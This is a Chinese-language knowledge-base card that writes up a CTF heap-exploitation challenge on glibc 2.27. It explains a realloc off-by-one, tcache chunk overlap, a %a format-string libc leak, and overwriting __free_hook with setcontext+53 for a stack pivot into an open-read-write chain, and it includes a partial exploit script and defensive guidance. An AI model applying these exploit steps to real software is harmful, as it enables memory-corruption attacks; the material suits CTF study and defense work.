---
id: binary-pwn-heap-realloc-menu-offbyone-tcache-overlap-freehook-setcontext-orw
title: realloc 菜单题 off-by-one 改相邻 chunk size 造 tcache overlapping，改 fd 打 __free_hook + setcontext 栈迁移 ORW（广东 GirlFriend）
type: scenario
domain: binary
path: binary/pwn/heap
technique: realloc-offbyone-tcache-overlap-freehook-orw
tags:
- pwn
- heap
- glibc-2.27
- realloc
- off-by-one
- tcache
- overlapping
- free-hook
- setcontext
- format-string
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1037
  verified_at: '2026-12-10T10:30:11+08:00'
  notes: 已核对原文全文及关键图 41-52：realloc 菜单/read size+1 off-by-one、%a 泄 libc（0x3EC7E3）、show 一次堆泄漏、0x168 覆盖 0x210 chunk size=f0 与 next=free_hook-8、tcache 取出 free_hook-8 写 setcontext+53 与 ORW、图51 free_hook=setcontext+53、图52 flag flag{...} 全部一致；2.27 entries 表头判断有图48 支撑。无来源泄漏；libc 2.27 为环境版本，未设 affected_versions
url: /docs/binary/pwn/heap/binary-pwn-heap-realloc-menu-offbyone-tcache-overlap-freehook-setcontext-orw/
draft: false
kb_aliases:
- GirlFriend 题解
- 广东 pwn
- realloc 作 add/free
- off_by_one 改 size overlapping
- tcache next 改 free_hook
- setcontext+53 栈迁移 ORW
- '%a 格式化字符串泄漏 libc'
---

## 一句话结论

程序用 `realloc(heaplist, size)` 实现 add（size 用户自选、size=0 即 free），且 `read(0, ptr, size+1)` 多读 1 字节形成 off-by-one；在 libc-2.27、show 只能泄漏一次堆指针、格式化字符串 `%a` 可绕过滤泄漏 libc 的条件下，先用 off-by-one 把相邻 chunk 的 size 低字节改大（0x111→0x171），让后续 0x168 分配的数据区覆盖到下一块头，把 0x210 chunk 的 size 改为 0xf0、其 tcache next 改为 `__free_hook-0x8`；再经「取出原 0x210 块→free 进别的 bin→再次 0x200 申请」命中 free_hook，写入 `setcontext+53` 与 ORW ROP，最后 free 触发栈迁移读出 flag。

## 原理

- **add/free 均由 realloc 实现**：反编译显示 `*(_QWORD *)heaplist = realloc(*(void **)heaplist, size);`，随后 `read(0, *(void **)heaplist, size + 1)`。因此：size=0 时 `realloc(p,0)` 等价 `free(p)`（realloc 边界语义）；size 由用户决定（≤0x300）；读入长度比申请长度多 1 字节，直接构成 off-by-one，可改写高地址相邻 chunk 的 size 低字节。
- **泄漏面**：show 有 `show_count > 0` 保护只能用一次，`puts(heaplist)` 可泄漏一次堆指针（用于判断布局）；`why ? reason` 处存在格式化字符串，`read` 只收 5 字节且带检查，但 `%a` 能通过并输出 libc 指针（形如 `0x0.07f37cb7ec7e3p-1022`），减去固定偏移 0x3EC7E3 得 libc 基址。
- **off-by-one 造成大小错位**：先后 add/free 0xf8、0x100、0x200 三个尺寸（0x100/0x110/0x210 chunk）布置好 tcache；再 `add(0xf8, "a"*0xf8 + "\x71")` 时 0xf9 字节写入 0xf8 可用区（0x100 chunk），最后 1 字节覆盖其物理相邻的 0x110 chunk 的 size 低字节：0x111→0x171。此后该块以 0x170 大小在 tcache 中流转。
- **overlapping 改写 0x210 chunk 的 tcache next**：以 `add(0x168, ...)` 申请（nb 0x170）命中原 0x110 chunk；由于 size 已被改大，其数据区（从 chunk+0x10 起）向后延伸覆盖到紧邻其后的 0x210 chunk 头部——`"a"*0x108` 之后写 `p64(0xf0)` 恰好落在 0x210 chunk 的 size 字段（chunk+0x118），`p64(free_hook_addr-0x8)` 落在其 fd（tcache next，chunk+0x120）。即把该块 size 改为 0xf0（使其下次 free 进入别的 size 类）、next 指向 `__free_hook-0x8`。
- **命中 free_hook**：`add(0x200)` 取出原 0x210 chunk（tcache 0x210 表头），随即 free——因 size 已是 0xf0，它进入对应小 size 的 tcache，空出 0x210 表头 = `__free_hook-0x8`；再 `add(0x200, payload)` 即返回 free_hook 附近地址，程序把 payload 写到该处：首个 qword 为 0（对齐/占位），`setcontext+53` 正好落在 `__free_hook`（图51），其后 `p64(rsp)+p64(ret)` 与 ORW 链由 setcontext 的 `mov rsp, [rdi+0xa0]` 取栈。
- **栈迁移执行 ORW**：payload 在 free_hook 后的某偏移处布置 `rsp = free_hook+0xa0` 与 `ret`，随后 open/read/write 链（在 libc 内写 ORW，避免再泄漏堆地址）；最后 `free()` 触发 `__free_hook` → `setcontext+53` → 栈切到 ORW → 读出 `./flag`（原文 flag 截图 `flag{...}`）。
- **libc-2.27 细节**：原文指出 2.27 的 tcache 是否可取用看**表头指针是否为空**（`entries[tc_idx] != NULL`）而不看 count，因此即使计数为 0 仍能申请到被篡改的表头（2.30 起改为按 count 判断），这是「count 为 0 仍能拿到 free_hook 块」的原因。

## 触发条件

- 目标为 glibc 2.27 环境（题目 libc-2.27-3ubuntu1.4/1.5），tcache 存在且无 key 等后续加固；
- 程序 add 由 `realloc` 实现且 size 用户可控（size=0 即 free），读入长度 `size+1` 造成 off-by-one；
- 存在一次可控的 libc 泄漏（此处为 `%a` 格式化字符串绕过检查）与一次堆泄漏（show 一次）；
- 申请次数受限但足够（本题 add 限 16 次、show 一次），允许按 EXP 顺序布置 tcache。

## 利用步骤

1. 按顺序 add/free 0xf8、0x100、0x200 三块，构造相邻的 0x100/0x110/0x210 chunk 并让 0x110、0x210 进入各自 tcache。
2. 走 `why ? reason` 格式化字符串，输入 `%a` 泄漏 libc 指针，减 0x3EC7E3 得 libc 基址；show 泄漏堆指针（可选，用于判断布局）。
3. `add(0xf8, "a"*0xf8 + "\x71")` 制造 off-by-one，把相邻 0x110 chunk 的 size 改为 0x171；free 回去。
4. `add(0x100, "FFFFFFF")`、free，让改大后的块以 0x170 类流转；`add(0x168, "a"*0x108 + p64(0xf0) + p64(free_hook-0x8))` 覆盖 0x210 chunk 的 size（0xf0）与 tcache next（free_hook-0x8），free。
5. `add(0x200, "aaa")` 取出原 0x210 chunk，free 使其进入别的小 size bin；`add(0x200, payload)` 命中 free_hook 附近，写入 `p64(0)+p64(setcontext+53)`、`ljust(0xa0)`、`p64(free_hook+0xa0)+p64(ret)` 与 ORW。
6. `free()` 触发 `__free_hook` 栈迁移执行 ORW，读 `./flag`。

## PoC

```
# 关键步骤（完整 EXP 见原文）
add(0xf8, b"aaa"); free()
add(0x100, b"aaa"); free()
add(0x200, b"a"*0x50 + p64(0x170) + p64(0x200-0x50)); free()

# %a 泄漏 libc：libc_base = int(泄漏,16) - 0x3EC7E3

# off-by-one 改相邻 chunk size：0x111 -> 0x171
add(0xf8, b"a"*0xf8 + b"\x71"); free()

# overlapping 改 0x210 chunk 的 size/fd（next）
add(0x100, b"FFFFFFF"); free()
add(0x168, b"a"*0x108 + p64(0xf0) + p64(free_hook_addr - 0x8)); free()

# 取出原 0x210 chunk，为 free_hook 腾出 tcache 表头
add(0x200, b"aaa"); free()

payload = p64(0) + p64(setcontext_addr)   # setcontext_addr = libc.setcontext + 53
payload = payload.ljust(0xa0, b"\x00")
payload += p64(free_hook_addr + 0xa0) + p64(ret)  # rsp 取自 [rdi+0xa0]
payload += orw                              # open("./flag") -> read -> write
add(0x200, payload)
free()                                      # 触发 __free_hook -> setcontext -> ORW
```

原文实测：libc 基址泄漏成功、free_hook 被写入 `setcontext+53`（图51），ORW 输出 `flag{...}`（图52）。

## 变体与关联

- 变体：off-by-one 也可以只改 size 最低位造出「大块套小块」的 tcache overlapping 后仍走 fastbin dup / unsorted bin 攻击；收尾可换 `__free_hook=system`（若可控 `/bin/sh` 参数）或 `__malloc_hook`+one_gadget（2.27 仍保留 hook）。
- 关联：`binary-pwn-heap-realloc-size0-free-tcache-dup-freehook` 使用同一「realloc size=0 即 free」原语，但走 unsorted 泄漏 + tcache double-free + free_hook=system，与本卡的 off-by-one/overlapping + setcontext ORW 链不同；`binary-pwn-heap-realloc-expand-unlink-overlap-arbitrary-alloc` 是 realloc 的 unlink overlapping（本题未用该路径，原文注明）；`binary-pwn-heap-glibc231-tcache-counts-malloc-hook-onegadget` 覆盖 2.31 tcache counts 行为，与本卡 2.27 表头判断差异互补。
- 边界：libc 2.27 无 tcache key/double-free 检查与 safe-linking；2.30+ 需处理 counts 与 safe-linking；free_hook 在 2.34+ 已移除，需换 FSOP/IO 链。

## 检测与防御

- 程序侧：读入长度必须等于申请长度（修复 `size+1` off-by-one）；realloc 封装中对 size 做上限与类检查；show/格式化字符串入口禁止用户控制格式串（`printf(buf)` 应为 `printf("%s", buf)`）；限制申请次数不能替代内存安全。
- 分配器侧：升级 glibc（tcache key、safe-linking、2.34+ 移除 hook）；使用 hardened allocator 与 MTE/CFI 降低任意写收尾面。
- 检测：二进制中出现 `realloc` + 用户可控 size + `read(fd, ptr, size+1)` 的模式；`%a` 等非常规格式串探测；运行期 free_hook/malloc_hook 区域被写、setcontext 使用与异常栈迁移。
